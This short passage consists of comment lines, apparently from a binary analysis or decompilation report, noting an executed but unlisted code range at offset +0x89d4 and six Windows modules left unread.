//   not written: code at +0x89d4 to +0x89eb: it ran, and no function that is listed here reaches it
// other modules where code ran: 0 written of 6
//   not written: 6 modules of Windows: they are not the program: not read
